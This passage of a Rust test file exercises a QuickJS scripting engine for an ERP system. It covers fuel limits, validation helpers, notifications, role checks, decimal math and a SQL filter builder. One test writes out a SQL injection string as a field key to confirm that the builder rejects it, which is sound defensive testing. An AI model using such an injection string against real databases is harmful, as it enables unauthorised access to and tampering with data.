            run(&engine, "while (true) {}", &mut data).expect_err("infinite loop must be stopped");
        assert!(
            err.to_string().contains("fuel exhausted"),
            "unexpected error: {}",
            err
        );
        assert!(
            started.elapsed() < Duration::from_secs(5),
            "fuel limit must stop the loop quickly"
        );
        assert!(engine.fuel_used() >= DEFAULT_MAX_FUEL);
    }

    #[test]
    pub(super) fn test_fuel_exhaustion_cannot_be_caught() {
        let engine = QuickJsEngine::new().expect("engine");
        let mut data = serde_json::json!({});
        let script = r#"
            try { while (true) {} } catch (e) { rec.swallowed = true; }
        "#;
        let err = run(&engine, script, &mut data).expect_err("interrupt must not be catchable");
        assert!(err.to_string().contains("fuel exhausted"));
        assert!(data.get("swallowed").is_none());
    }

    #[test]
    pub(super) fn test_fuel_budget_is_configurable_and_reported() {
        let script = "let s = 0; for (let i = 0; i < 300000; i++) { s += i; } rec.sum = s;";

        let small = QuickJsEngine::with_limits(
            ScriptServices::default(),
            ExecutionLimits::with_fuel(Some(100_000)),
        )
        .expect("engine");
        let mut data = serde_json::json!({});
        assert!(
            run(&small, script, &mut data).is_err(),
            "300k iterations exceed a 100k budget"
        );

        let large = QuickJsEngine::with_limits(
            ScriptServices::default(),
            ExecutionLimits::with_fuel(Some(5_000_000)),
        )
        .expect("engine");
        let mut data = serde_json::json!({});
        run(&large, script, &mut data).expect("5M budget is enough");
        assert_eq!(
            data.get("sum").and_then(|v| v.as_i64()),
            Some(44_999_850_000)
        );
        assert!(
            large.fuel_used() >= 300_000,
            "fuel used should reflect loop iterations, got {}",
            large.fuel_used()
        );

        let mut data = serde_json::json!({});
        run(&large, "rec.ok = true;", &mut data).expect("trivial script");
        assert!(
            large.fuel_used() < 100_000,
            "meter must reset between executions"
        );
    }

    #[cfg(feature = "wasm")]
    #[test]
    pub(super) fn test_quickjs_extensions_wasm_events() {
        let wasm = Arc::new(WasmEngine::new().expect("Failed to create WasmEngine"));
        let wat = r#"
            (module
                (func (export "calc_tax") (param f64 f64) (result f64)
                    local.get 0
                    local.get 1
                    f64.mul
                )
            )
        "#;
        wasm.load_module("tax_calc", wat.as_bytes())
            .expect("Failed to load wat");

        let events = Arc::new(EventRegistry::new());
        events.register(EventSubscriber {
            id: Uuid::new_v4(),
            publisher: "SalesOrder".to_string(),
            event_name: "onPostDiscount".to_string(),
            subscriber_name: "DiscountMod".to_string(),
            method_name: "Apply".to_string(),
            priority: 10,
            script: "rec.discountApplied = true;".to_string(),
            is_active: true,
        });

        let engine = QuickJsEngine::with_services(Some(wasm), None, Some(events)).expect("engine");
        let mut data = serde_json::json!({ "subtotal": 100.0, "taxRate": 0.20 });
        let script = r#"
            rec.tax = ctx.wasm.invoke("tax_calc", "calc_tax", rec.subtotal, rec.taxRate);
            const evt = ctx.events.publish("SalesOrder", "onPostDiscount", { discountApplied: false });
            rec.discountEventFired = evt.discountApplied;
            try { ctx.wasm.invoke("missing_module", "f", 1, 2); rec.missingThrew = false; }
            catch (e) { rec.missingThrew = true; }
            try { ctx.sidecar.call("svc", "/x", {}); rec.sidecarThrew = false; }
            catch (e) { rec.sidecarThrew = true; }
        "#;
        run(&engine, script, &mut data).expect("execution");
        assert_eq!(data.get("tax").and_then(|v| v.as_f64()), Some(20.0));
        assert_eq!(
            data.get("discountEventFired").and_then(|v| v.as_bool()),
            Some(true)
        );
        assert_eq!(
            data.get("missingThrew").and_then(|v| v.as_bool()),
            Some(true)
        );
        assert_eq!(
            data.get("sidecarThrew").and_then(|v| v.as_bool()),
            Some(true)
        );
    }

    #[test]
    pub(super) fn test_publish_without_registry_throws() {
        let engine = QuickJsEngine::new().expect("engine");
        let mut data = serde_json::json!({});
        let err =
            run(&engine, "ctx.events.publish('A', 'b', {});", &mut data).expect_err("no registry");
        assert!(err.to_string().contains("Event registry is not available"));
    }

    #[test]
    pub(super) fn test_quickjs_rec_erp_helpers() {
        let engine = QuickJsEngine::new().expect("engine");
        let mut data = serde_json::json!({
            "status": "Approved",
            "customerNo": "CUST001",
            "unitPrice": 49.99,
            "quantity": 5,
            "emailAddress": "finance@example.com"
        });
        let script = r#"
            // Positive testField validations
            rec.testField("status", "Approved");
            rec.testField("customerNo");

            // Friendly error on expected value mismatch
            let mismatchErr = "";
            try {
                rec.testField("status", "Draft");
            } catch (e) {
                mismatchErr = e.message;
            }
            if (!mismatchErr.includes("'Status' in Note must be equal to 'Draft' (current value is 'Approved').")) {
                throw new Error("Unexpected mismatch error message: " + mismatchErr);
            }

            // Custom message override on testField
            let customErr = "";
            try {
                rec.testField("status", "Draft", "Custom status error occurred.");
            } catch (e) {
                customErr = e.message;
            }
            if (customErr !== "Custom status error occurred.") {
                throw new Error("Custom message did not override: " + customErr);
            }

            // Friendly error on blank field
            let blankErr = "";
            try {
                rec.testField("missingField");
            } catch (e) {
                blankErr = e.message;
            }
            if (!blankErr.includes("'Missing Field' in Note must not be blank.")) {
                throw new Error("Unexpected blank error message: " + blankErr);
            }

            // require() function checks
            require(1 + 1 === 2, "Math error");
            let reqErr = "";
            try {
                require(false);
            } catch (e) {
                reqErr = e.message;
            }
            if (reqErr !== "Validation requirement failed.") {
                throw new Error("Unexpected default require error: " + reqErr);
            }

            // require() with field and expected
            let reqFieldErr = "";
            try {
                require(false, "approvalStatus", "Approved");
            } catch (e) {
                reqFieldErr = e.message;
            }
            if (!reqFieldErr.includes("'Approval Status' requirement failed: expected 'Approved'.")) {
                throw new Error("Unexpected require field error: " + reqFieldErr);
            }

            // Convenience methods: testNotEmpty, testPositive, testRange, testEmail
            rec.testNotEmpty("customerNo");
            rec.testPositive("unitPrice");
            rec.testRange("quantity", 1, 10);
            rec.testEmail("emailAddress");

            // Verify testPositive error
            let posErr = "";
            try {
                rec.quantity = -5;
                rec.testPositive("quantity");
            } catch (e) {
                posErr = e.message;
            }
            if (!posErr.includes("'Quantity' must be greater than zero.")) {
                throw new Error("Unexpected testPositive error: " + posErr);
            }

            // Verify testEmail error
            let emailErr = "";
            try {
                rec.emailAddress = "invalid-email";
                rec.testEmail("emailAddress");
            } catch (e) {
                emailErr = e.message;
            }
            if (!emailErr.includes("'invalid-email' is not a valid email address for 'Email Address'.")) {
                throw new Error("Unexpected testEmail error: " + emailErr);
            }

            rec.testedHelpers = true;
        "#;
        run(&engine, script, &mut data).expect("execution");
        assert_eq!(
            data.get("testedHelpers").and_then(|v| v.as_bool()),
            Some(true)
        );
    }

    #[test]
    pub(super) fn test_quickjs_ui_toast_and_messaging() {
        let engine = QuickJsEngine::new().expect("engine");
        let mut data = serde_json::json!({ "orderNo": "SO-9999", "amount": 2500.00 });
        let script = r#"
            ctx.ui.success("Order SO-9999 released successfully", "Release Done");
            ctx.ui.warning("Amount exceeds $2000 threshold", { duration: 8000 });
            ui.info("Tax calculation updated");
            toast({
                title: "Action Item",
                message: "Verify shipping address",
                type: "warning",
                duration: 6000,
                action: { label: "Review", url: "/orders/SO-9999" }
            });
            rec.processed = true;
        "#;
        run(&engine, script, &mut data).expect("execution");
        let msgs = data
            .get("_system_messages")
            .and_then(|v| v.as_array())
            .expect("messages");
        assert_eq!(msgs.len(), 4);
        assert_eq!(
            msgs[0].get("type").and_then(|v| v.as_str()),
            Some("success")
        );
        assert_eq!(
            msgs[0].get("title").and_then(|v| v.as_str()),
            Some("Release Done")
        );
        assert_eq!(msgs[1].get("duration").and_then(|v| v.as_i64()), Some(8000));
        assert_eq!(msgs[2].get("type").and_then(|v| v.as_str()), Some("info"));
        assert_eq!(
            msgs[3]
                .get("action")
                .and_then(|a| a.get("label"))
                .and_then(|l| l.as_str()),
            Some("Review")
        );
    }

    #[test]
    pub(super) fn test_quickjs_ui_notify_variations() {
        let engine = QuickJsEngine::new().expect("engine");
        let mut data = serde_json::json!({ "id": "TEST-1" });
        let script = r#"
            // 1. Single string message (default success)
            ctx.ui.notify("Action executed successfully");

            // 2. Severity first, message second
            ctx.ui.notify("success", "Operation finished via severity-first");

            // 3. Message first, severity second
            ctx.ui.notify("Warning: check thresholds", "warning");

            // 4. Message first, custom title second
            ctx.ui.notify("Data synchronized", "Sync Title");

            // 5. Options object
            ctx.ui.notify({ message: "Validation error occurred", severity: "error", target: "toast" });

            // 6. ctx.notify root alias
            ctx.notify("info", "toast", "Root notification emitted", "field1", "Root Title", 3000);
        "#;
        run(&engine, script, &mut data).expect("execution");
        let msgs = data
            .get("_system_messages")
            .and_then(|v| v.as_array())
            .expect("messages");
        assert_eq!(msgs.len(), 6);

        // 1
        assert_eq!(msgs[0].get("message").and_then(|v| v.as_str()), Some("Action executed successfully"));
        assert_eq!(msgs[0].get("type").and_then(|v| v.as_str()), Some("success"));

        // 2
        assert_eq!(msgs[1].get("message").and_then(|v| v.as_str()), Some("Operation finished via severity-first"));
        assert_eq!(msgs[1].get("type").and_then(|v| v.as_str()), Some("success"));

        // 3
        assert_eq!(msgs[2].get("message").and_then(|v| v.as_str()), Some("Warning: check thresholds"));
        assert_eq!(msgs[2].get("type").and_then(|v| v.as_str()), Some("warning"));

        // 4
        assert_eq!(msgs[3].get("message").and_then(|v| v.as_str()), Some("Data synchronized"));
        assert_eq!(msgs[3].get("title").and_then(|v| v.as_str()), Some("Sync Title"));

        // 5
        assert_eq!(msgs[4].get("message").and_then(|v| v.as_str()), Some("Validation error occurred"));
        assert_eq!(msgs[4].get("type").and_then(|v| v.as_str()), Some("error"));

        // 6
        assert_eq!(msgs[5].get("message").and_then(|v| v.as_str()), Some("Root notification emitted"));
        assert_eq!(msgs[5].get("type").and_then(|v| v.as_str()), Some("info"));
    }

    #[test]
    pub(super) fn test_ctx_sdk_pure_helpers() {
        let engine = QuickJsEngine::new().expect("engine");
        let ctx = SessionContext {
            roles: vec!["FINANCE_MANAGER".to_string()],
            ..SessionContext::default()
        };
        let mut data = serde_json::json!({ "code": "N-100", "content": "Initial Note" });
        let script = r#"
            ctx.ui.openModal("NoteCard", { id: rec.code });
            ctx.ui.navigate("/pages/NoteList");
            ctx.ui.setFieldVisible("content", true);
            ctx.ui.setFieldEditable("code", false);
            if (!ctx.security.hasRole("finance_manager")) throw new Error("Role check failed");
            ctx.security.requireRole("FINANCE_MANAGER");
            const noteModel = ctx.db.getModel("Note");
            if (!noteModel || typeof noteModel.findMany !== "function") throw new Error("ctx.db.getModel failed");
            rec.directivesCount = ctx.ui.getDirectives().length;
        "#;
        let mut logs = Vec::new();
        engine
            .execute_trigger(
                "Note", "onInsert", script, &mut data, None, &ctx, None, &mut logs,
            )
            .expect("execution");
        assert_eq!(
            data.get("directivesCount").and_then(|v| v.as_i64()),
            Some(4)
        );
    }

    #[test]
    pub(super) fn test_has_role_requires_the_exact_role() {
        let engine = QuickJsEngine::new().expect("engine");
        let ctx = SessionContext {
            roles: vec!["Admin".to_string(), "SUPER_ADMIN".to_string()],
            ..SessionContext::default()
        };
        let mut data = serde_json::json!({});
        let script = r#"
            rec.admin = ctx.security.hasRole("admin");
            rec.finance = ctx.security.hasRole("FINANCE_MANAGER");
            try { ctx.security.requireRole("FINANCE_MANAGER"); rec.required = true; }
            catch (e) { rec.required = false; }
        "#;
        let mut logs = Vec::new();
        engine
            .execute_trigger(
                "Note", "onInsert", script, &mut data, None, &ctx, None, &mut logs,
            )
            .expect("execution");
        assert_eq!(data.get("admin").and_then(|v| v.as_bool()), Some(true));
        assert_eq!(
            data.get("finance").and_then(|v| v.as_bool()),
            Some(false),
            "admin must not imply other roles"
        );
        assert_eq!(data.get("required").and_then(|v| v.as_bool()), Some(false));
    }

    #[test]
    pub(super) fn test_quickjs_typescript_declarations_and_record_constructors() {
        let engine = QuickJsEngine::new().expect("engine");
        let mut data = serde_json::json!({ "code": "N-001", "content": "hello world" });
        let script = r#"
            let title: string = rec.content.toUpperCase();
            let count: number = 42;
            let active: boolean = true;
            let testDate: Date = new Date("2026-10-15T00:00:00.000Z");
            let price: Decimal = Decimal("125.50").add("4.50");
            let childNote: Note = new Note({ code: "N-002", content: "Child note" });
            childNote.testField("code");
            const lookup: Map<string, number> = new Map<string, number>();
            lookup.set("A", 10);
            const tags: Set<string> = new Set<string>(["bos", "ts"]);
            const meta: { code: string; year: number } = { code: rec.code, year: testDate.getUTCFullYear() };
            const { code, content }: NoteRecord = rec;
            const pair: [string, number] = [code, lookup.get("A")!];
            let evalBlocked: boolean = false;
            try { eval("1 + 1"); } catch (err: unknown) { evalBlocked = true; }
            rec.content = `${title}|${count}|${active}|${price.toString()}|${childNote.code}|${meta.year}|${pair[1]}|${tags.has("ts")}|${evalBlocked}`;
        "#;
        run(&engine, script, &mut data).expect("TypeScript execution");
        assert_eq!(
            data.get("content").and_then(|v| v.as_str()),
            Some("HELLO WORLD|42|true|130|N-002|2026|10|true|true")
        );
    }

    #[test]
    pub(super) fn test_decimal_helpers_and_error_reporting() {
        let engine = QuickJsEngine::new().expect("engine");
        let mut data = serde_json::json!({ "code": "N-500" });
        let script = r#"
            const a: Decimal = Decimal("100.25");
            const b: Decimal = Decimal("50.75");
            if (!a.gt(b) || !a.gte("100.25") || !b.lt(a) || !b.lte(50.75) || a.isZero() || !a.isPositive()) {
                throw new Error("Decimal comparison helpers failed");
            }
            const neg: Decimal = Decimal("-25.50");
            if (!neg.isNegative() || !neg.abs().eq("25.50")) throw new Error("Decimal abs/isNegative failed");
            const total = Decimal("1250.755").mul(3).add(Decimal("1250.755").mul(3).mul("0.18")).round(2);
            rec.content = `OK:${a.add(b).toString()}:${neg.abs().toString()}:${total.toString()}`;
        "#;
        run(&engine, script, &mut data).expect("decimal");
        assert_eq!(
            data.get("content").and_then(|v| v.as_str()),
            Some("OK:151:25.5:4427.67")
        );

        let err = run(
            &engine,
            r#"throw new Error("Custom validation failure on field X");"#,
            &mut data,
        )
        .expect_err("must fail");
        assert!(
            err.to_string()
                .contains("Custom validation failure on field X"),
            "got: {}",
            err
        );
    }

    pub(super) fn note_types(col: &str) -> Option<String> {
        match col {
            "title" | "status" => Some("character varying".to_string()),
            "priority" => Some("integer".to_string()),
            "created_at" => Some("timestamp with time zone".to_string()),
            "id" => Some("uuid".to_string()),
            "payload" => Some("jsonb".to_string()),
            _ => None,
        }
    }

    #[test]
    pub(super) fn test_build_filter_sql_typed_params_groups_and_projection() {
        let opts = serde_json::json!({
            "where": {
                "title": { "contains": "urgent" },
                "priority": { "gte": 3, "in": [3, 4, 5] },
                "OR": [ { "status": "Open" }, { "status": { "eq": "InProgress" } } ]
            },
            "orderBy": { "createdAt": "desc" },
            "select": ["id", "title", "status"],
            "take": 25,
            "skip": 10
        });
        let (sql, params) =
            QuickJsEngine::build_filter_sql("note", &opts, &note_types, None, None).expect("sql");
        assert!(
            sql.contains(
                "jsonb_build_object('id', t.\"id\", 'title', t.\"title\", 'status', t.\"status\")"
            ),
            "{}",
            sql
        );
        // Object keys are visited in sorted order: OR, priority, title.
        assert!(
            sql.contains(
                "((t.\"status\" = $1::character varying) OR (t.\"status\" = $2::character varying))"
            ),
            "{}",
            sql
        );
        assert!(sql.contains("t.\"priority\" >= $3::integer"), "{}", sql);
        assert!(
            sql.contains("t.\"priority\" IN ($4::integer, $5::integer, $6::integer)"),
            "{}",
            sql
        );
        assert!(
            sql.contains("t.\"title\"::text ILIKE '%' || $7::text || '%'"),
            "{}",
            sql
        );
        assert!(sql.contains("ORDER BY t.\"created_at\" DESC"), "{}", sql);
        assert!(sql.contains("LIMIT 25 OFFSET 10"), "{}", sql);
        assert_eq!(params.len(), 7);
        assert_eq!(params[0].as_deref(), Some("Open"));
        assert_eq!(params[1].as_deref(), Some("InProgress"));
        assert_eq!(params[2].as_deref(), Some("3"));
        assert_eq!(params[6].as_deref(), Some("urgent"));
    }

    #[test]
    pub(super) fn test_build_filter_sql_rejects_bad_input() {
        let bad_op = serde_json::json!({ "where": { "title": { "regex": ".*" } } });
        assert!(QuickJsEngine::build_filter_sql("note", &bad_op, &note_types, None, None).is_err());

        let bad_dir = serde_json::json!({ "orderBy": { "title": "sideways" } });
        assert!(
            QuickJsEngine::build_filter_sql("note", &bad_dir, &note_types, None, None).is_err()
        );

        let injection = serde_json::json!({ "where": { "title\" = '' OR 1=1 --": "x" } });
        assert!(
            QuickJsEngine::build_filter_sql("note", &injection, &note_types, None, None).is_err()
        );

        let negative = serde_json::json!({ "take": -1 });
        assert!(
            QuickJsEngine::build_filter_sql("note", &negative, &note_types, None, None).is_err()
        );
    }

    #[test]
    pub(super) fn test_unpaged_find_many_is_capped_not_truncated() {
        let (sql, _) = QuickJsEngine::build_filter_sql(
            "note",
            &serde_json::json!({}),
            &note_types,
            None,
            None,
        )
        .expect("sql");
        assert!(
            sql.contains(&format!("LIMIT {}", MAX_UNPAGED_ROWS + 1)),
            "{}",
            sql
        );
        assert!(!sql.contains("LIMIT 100 "), "{}", sql);
    }

    #[test]
    pub(super) fn test_empty_in_and_json_equality() {
        let opts =
            serde_json::json!({ "where": { "status": { "in": [] }, "payload": { "a": 1 } } });
        let (sql, params) =
            QuickJsEngine::build_filter_sql("note", &opts, &note_types, None, None).expect("sql");
        assert!(sql.contains("FALSE"), "{}", sql);
        assert!(sql.contains("t.\"payload\" = $1::jsonb"), "{}", sql);
        assert_eq!(params[0].as_deref(), Some(r#"{"a":1}"#));
    }

    #[test]
    pub(super) fn test_key_predicate_typing() {
        let mut columns = HashMap::new();
        for (n, t) in [
            ("_id", "uuid"),
            ("no", "character varying"),
            ("line_no", "integer"),
        ] {
            columns.insert(
                n.to_string(),
                ColumnMeta {
                    sql_type: t.to_string(),
                    generated: false,
                },
            );
        }
        let by_code = TableMeta {
            physical: "x".into(),
            columns: columns.clone(),
            key_column: "no".into(),
            data_per_company: false,
            is_immutable_ledger: false,
            flow_fields: Vec::new(),
        };
        assert_eq!(
            by_code.key_predicate("SO-1", 1).as_deref(),
            Some("t.\"no\" = $1::character varying")
        );
        let uuid = Uuid::new_v4().to_string();
        assert_eq!(
            by_code.key_predicate(&uuid, 1).as_deref(),
            Some("(t.\"_id\" = $1::uuid OR t.\"no\" = $1::character varying)")
        );

        let by_int = TableMeta {
            physical: "x".into(),
            columns,
            key_column: "line_no".into(),
            data_per_company: false,
            is_immutable_ledger: false,
            flow_fields: Vec::new(),
        };
        assert_eq!(
            by_int.key_predicate("10000", 2).as_deref(),
            Some("t.\"line_no\" = $2::integer")
        );
        assert_eq!(by_int.key_predicate("abc", 2), None);
    }

    #[test]
    pub(super) fn test_argon2_hash_verify_and_decimal_cmp() {
        let engine = QuickJsEngine::new().expect("engine");
        let mut data = serde_json::json!({ "status": "init" });
        let script = r#"
            const hash = ctx.crypto.bcryptHash("S3cretP@ss!");
            if (!hash.startsWith("$2")) {
                throw new Error("Unexpected Bcrypt hash format: " + hash);
            }
            if (!ctx.crypto.bcryptVerify("S3cretP@ss!", hash)) {
                throw new Error("Bcrypt verification failed for valid password");
            }
            if (ctx.crypto.bcryptVerify("WrongPassword", hash)) {
                throw new Error("Bcrypt verification succeeded for wrong password");
            }
            if (ctx.decimal("100.50").cmp("20.25") <= 0) {
                throw new Error("Decimal.cmp failed");
            }
            if (!ctx.user || !ctx.user.id) {
                throw new Error("ctx.user alias missing");
            }
            rec.status = "verified";
        "#;
        run(&engine, script, &mut data).expect("bcrypt and decimal cmp");
        assert_eq!(
            data.get("status").and_then(|v| v.as_str()),
            Some("verified")
        );
    }

    #[test]
    pub(super) fn test_execute_aot_bytecode_module() {
        let js = r#"
            export function calculate(a, b) {
                return a * 2 + b;
            }
            export default calculate;
        "#;
        let bytecode = bosc_analyzer::BytecodeCompiler::compile_js_to_bytecode("calc_module", js)
            .expect("AOT bytecode compilation must succeed");

        let rt = rquickjs::Runtime::new().expect("runtime");
        let ctx = rquickjs::Context::full(&rt).expect("context");

        let result: i32 = ctx.with(|ctx| {
            let module = unsafe { rquickjs::Module::load(ctx.clone(), &bytecode) }
                .expect("Module::load must succeed on compiled bytecode");
            let (eval_module, _) = module.eval().expect("module.eval must succeed");
            let func: rquickjs::Function = eval_module.get("calculate").expect("get calculate function");
            func.call((10, 5)).expect("call calculate")
        });

        assert_eq!(result, 25, "Bytecode execution result must match 10 * 2 + 5 = 25");
    }

    #[test]
    pub(super) fn test_semantic_helpers_and_codeunit_proxy() {
        let engine = QuickJsEngine::new().expect("engine");
        let mut data = serde_json::json!({ "status": "init" });
        let script = r#"
            if (typeof today !== "function" || !today().match(/^\d{4}-\d{2}-\d{2}$/)) {
                throw new Error("today() must return YYYY-MM-DD: " + today());
            }
            if (typeof now !== "function" || !now().includes("T")) {
                throw new Error("now() must return ISO string: " + now());
            }
            if (typeof afterMinutes !== "function" || !afterMinutes(10).includes("T")) {
                throw new Error("afterMinutes() must return ISO string");
            }
            if (typeof afterDays !== "function" || !afterDays(7).includes("T")) {
                throw new Error("afterDays() must return ISO string");
            }
            rec.today = today();
            rec.status = "helpers_verified";
        "#;
        run(&engine, script, &mut data).expect("temporal helpers must execute cleanly");
        assert_eq!(
            data.get("status").and_then(|v| v.as_str()),
            Some("helpers_verified")
        );
        assert!(data.get("today").is_some());
    }

    #[test]
    pub(super) fn test_model_constructor_helpers() {
        let engine = QuickJsEngine::new().expect("engine");
        let mut data = serde_json::json!({ "status": "init" });
        let script = r#"
            const M = Customer;
            if (typeof M.require !== "function") throw new Error("M.require missing");
            if (typeof M.requireActive !== "function") throw new Error("M.requireActive missing");
            if (typeof M.lockRequired !== "function") throw new Error("M.lockRequired missing");
            if (typeof M.ensure !== "function") throw new Error("M.ensure missing");
            if (typeof M.insertMany !== "function") throw new Error("M.insertMany missing");
            rec.status = "model_helpers_verified";
        "#;
        run(&engine, script, &mut data).expect("model helpers must be present");
        assert_eq!(
            data.get("status").and_then(|v| v.as_str()),
            Some("model_helpers_verified")
        );
    }

    #[test]
    pub(super) fn test_record_prototype_singleton_and_transfer_fields() {
        let engine = QuickJsEngine::new().expect("engine");
        let mut data = serde_json::json!({
            "id": "INV-001",
            "itemNo": "OLD-ITEM",
            "quantity": 5
        });
        let script = r#"
            // 1. Verify transferFields copies matching fields, skips pks & system keys
            const sourceLine = {
                id: "ORD-999",
                itemNo: "ITM-1001",
                description: "Enterprise Server Rack",
                unitPrice: "2499.00",
                discountPct: 10,
                createdAt: "2026-01-01T00:00:00Z"
            };

            rec.transferFields(sourceLine, { except: ["discountPct"] });
            if (rec.id !== "INV-001") throw new Error("transferFields must preserve target PK id: " + rec.id);
            if (rec.itemNo !== "ITM-1001") throw new Error("transferFields failed to copy itemNo");
            if (rec.description !== "Enterprise Server Rack") throw new Error("transferFields failed to copy description");
            if (rec.discountPct !== undefined) throw new Error("transferFields must respect except list");
            if (rec.createdAt !== undefined) throw new Error("transferFields must skip system audit keys");

            // 2. Verify prototype singleton
            const r1 = SalesLine({ id: "1", amount: 10 });
            const r2 = SalesLine({ id: "2", amount: 20 });
            if (Object.getPrototypeOf(r1) !== Object.getPrototypeOf(r2)) {
                throw new Error("Records of the same table must share a static prototype singleton!");
            }

            rec.status = "transfer_fields_verified";
        "#;
        run(&engine, script, &mut data).expect("transferFields and prototype singleton must pass");
        assert_eq!(
            data.get("status").and_then(|v| v.as_str()),
            Some("transfer_fields_verified")
        );
        assert_eq!(data.get("itemNo").and_then(|v| v.as_str()), Some("ITM-1001"));
    }

    #[test]
    pub(super) fn test_enhanced_decimal_and_cursor() {
        let engine = QuickJsEngine::new().expect("engine");
        let mut data = serde_json::json!({ "status": "init" });
        let script = r#"
            // Decimal enhancements
            const amount = ctx.decimal("1000.00");
            const tax = amount.pct(18); // 18% tax
            if (tax.toString() !== "180") throw new Error("pct(18) expected 180, got: " + tax.toString());

            const neg = ctx.decimal("-45.50");
            if (neg.abs().toString() !== "45.5") throw new Error("abs() failed: " + neg.abs().toString());

            const clamped = ctx.decimal("150").clamp(10, 100);
            if (clamped.toString() !== "100") throw new Error("clamp(10, 100) on 150 expected 100, got: " + clamped.toString());

            const mn = ctx.decimal("50").min(10, 80);
            if (mn.toString() !== "10") throw new Error("min() failed: " + mn.toString());

            const mx = ctx.decimal("50").max(10, 80);
            if (mx.toString() !== "80") throw new Error("max() failed: " + mx.toString());

            // Decimal.from alias
            const fromVal = ctx.decimal.from("250.75");
            if (fromVal.toString() !== "250.75") throw new Error("decimal.from failed: " + fromVal.toString());

            // Table cursor generator
            if (typeof Customer.cursor !== "function") throw new Error("Customer.cursor generator missing");

            rec.status = "decimal_and_cursor_verified";
        "#;
        run(&engine, script, &mut data).expect("enhanced decimal and cursor must succeed");
        assert_eq!(
            data.get("status").and_then(|v| v.as_str()),
            Some("decimal_and_cursor_verified")
        );
    }

    #[test]
    pub(super) fn test_stdlib_extensions_and_assertion_primitives() {
        let engine = QuickJsEngine::new().expect("engine");
        let mut data = serde_json::json!({ "status": "init", "id": "REC-001" });
        let script = r#"
            // 1. ctx.assert & global assert
            ctx.assert(1 === 1, "math is broken");
            assert(true, "global assert failed");
            let threw = false;
            try {
                assert(false, "custom validation failure");
            } catch (e) {
                threw = e.message.includes("custom validation failure");
            }
            if (!threw) throw new Error("assert(false) failed to throw");

            // 2. ctx.ok & ctx.err
            const okRes = ctx.ok(100);
            if (!okRes.isOk || okRes.orError() !== 100) throw new Error("ctx.ok failed");
            const errRes = ctx.err("Entity not found", "NOT_FOUND");
            if (!errRes.isErr) throw new Error("ctx.err failed");
            let errThrew = false;
            try {
                errRes.orError();
            } catch (e) {
                errThrew = e.message.includes("Entity not found");
            }
            if (!errThrew) throw new Error("errRes.orError() failed to throw");

            // 3. ctx.str
            if (ctx.str.pad("42", 5, "0", true) !== "00042") throw new Error("pad left failed: " + ctx.str.pad("42", 5, "0", true));
            if (ctx.str.pad("42", 5, "x", false) !== "42xxx") throw new Error("pad right failed: " + ctx.str.pad("42", 5, "x", false));
            if (ctx.str.truncate("1234567890", 6) !== "123...") throw new Error("truncate failed: " + ctx.str.truncate("1234567890", 6));
            if (ctx.str.slugify("Hello World & Co!") !== "hello-world-co") throw new Error("slugify failed: " + ctx.str.slugify("Hello World & Co!"));
            if (ctx.str.titleCase("purchase order line") !== "Purchase Order Line") throw new Error("titleCase failed: " + ctx.str.titleCase("purchase order line"));

            // 4. ctx.date
            const som = ctx.date.startOf("2026-11-06", "month");
            if (som !== "2026-11-01") throw new Error("startOf month failed: " + som);
            const eom = ctx.date.endOf("2026-11-06", "month");
            if (eom !== "2026-11-30") throw new Error("endOf month failed: " + eom);
            const plusTen = ctx.date.addDays("2026-11-06", 10);
            if (plusTen !== "2026-11-16") throw new Error("addDays failed: " + plusTen);
            const diff = ctx.date.diffDays("2026-11-01", "2026-11-10");
            if (diff !== 9) throw new Error("diffDays failed: " + diff);
            // Monday 2026-11-02 to Friday 2026-11-06 = 5 business days
            const bDays = ctx.date.businessDays("2026-11-02", "2026-11-06");
            if (bDays !== 5) throw new Error("businessDays failed: " + bDays);

            // 5. ctx.tax (India GST & TDS)
            const gstRes = ctx.tax.gst(1000, 18);
            if (gstRes.taxableAmount !== "1000") throw new Error("GST taxableAmount failed: " + gstRes.taxableAmount);
            if (gstRes.totalTax !== "180") throw new Error("GST totalTax failed: " + gstRes.totalTax);
            if (gstRes.cgst !== "90") throw new Error("GST cgst failed: " + gstRes.cgst);
            if (gstRes.sgst !== "90") throw new Error("GST sgst failed: " + gstRes.sgst);
            if (gstRes.totalAmount !== "1180") throw new Error("GST totalAmount failed: " + gstRes.totalAmount);

            const tdsRes = ctx.tax.tds(10000, 10);
            if (tdsRes.tdsAmount !== "1000") throw new Error("TDS tdsAmount failed: " + tdsRes.tdsAmount);
            if (tdsRes.netAmount !== "9000") throw new Error("TDS netAmount failed: " + tdsRes.netAmount);

            // 6. ctx.lock.advisory
            const lockOk = ctx.lock.advisory("PO_ALLOCATION_KEY");
            if (!lockOk) throw new Error("ctx.lock.advisory failed");

            // 7. TableModel updateMany & deleteMany aliases
            if (typeof Customer.updateMany !== "function") throw new Error("Customer.updateMany missing");
            if (typeof Customer.deleteMany !== "function") throw new Error("Customer.deleteMany missing");

            // 8. rec.orError()
            if (rec.orError() !== rec) throw new Error("rec.orError() failed");

            // 9. ctx.email.send must refuse, not pretend to queue, without a database session
            let emailRefused = false;
            try {
                ctx.email.send({ to: "finance@company.com", subject: "Invoice #1001", body: "Invoice generated" });
            } catch (e) {
                emailRefused = String(e.message || e).includes("requires an active database session");
            }
            if (!emailRefused) throw new Error("ctx.email.send must fail without a session");

            rec.status = "stdlib_verified";
        "#;
        run(&engine, script, &mut data).expect("stdlib extensions and assertions must succeed");
        assert_eq!(data.get("status").and_then(|v| v.as_str()), Some("stdlib_verified"));
    }

    #[test]
    pub(super) fn test_quickjs_runtime_pool_reuse_and_concurrency() {
        // Initial warmup to ensure pool has at least 1 runtime
        {
            let engine = QuickJsEngine::new().expect("initial engine");
            let mut data = serde_json::json!({ "step": 1 });
            run(&engine, "rec.step = 2;", &mut data).expect("run 1");
            assert_eq!(data.get("step").and_then(|v| v.as_i64()), Some(2));
            // engine drops here, runtime returned to RUNTIME_POOL
        }

        // Verify pool now contains at least one runtime
        let pool_len_before = RUNTIME_POOL.lock().map(|p| p.len()).unwrap_or(0);
        assert!(pool_len_before >= 1, "Pool should have at least 1 idle runtime after drop");

        // Subsequent checkout should reuse runtime from pool
        {
            let engine = QuickJsEngine::new().expect("reused engine");
            let mut data = serde_json::json!({ "val": 40 });
            run(&engine, "rec.val += 2;", &mut data).expect("run 2");
            assert_eq!(data.get("val").and_then(|v| v.as_i64()), Some(42));
        }

        // Multi-threaded concurrent execution test
        let mut handles = Vec::new();
        for i in 0..8 {
            let handle = std::thread::spawn(move || {
                let engine = QuickJsEngine::new().expect("threaded engine");
                let mut data = serde_json::json!({ "thread": i, "out": 0 });
                run(&engine, &format!("rec.out = rec.thread * 10;"), &mut data).expect("thread run");
                assert_eq!(data.get("out").and_then(|v| v.as_i64()), Some(i * 10));
            });
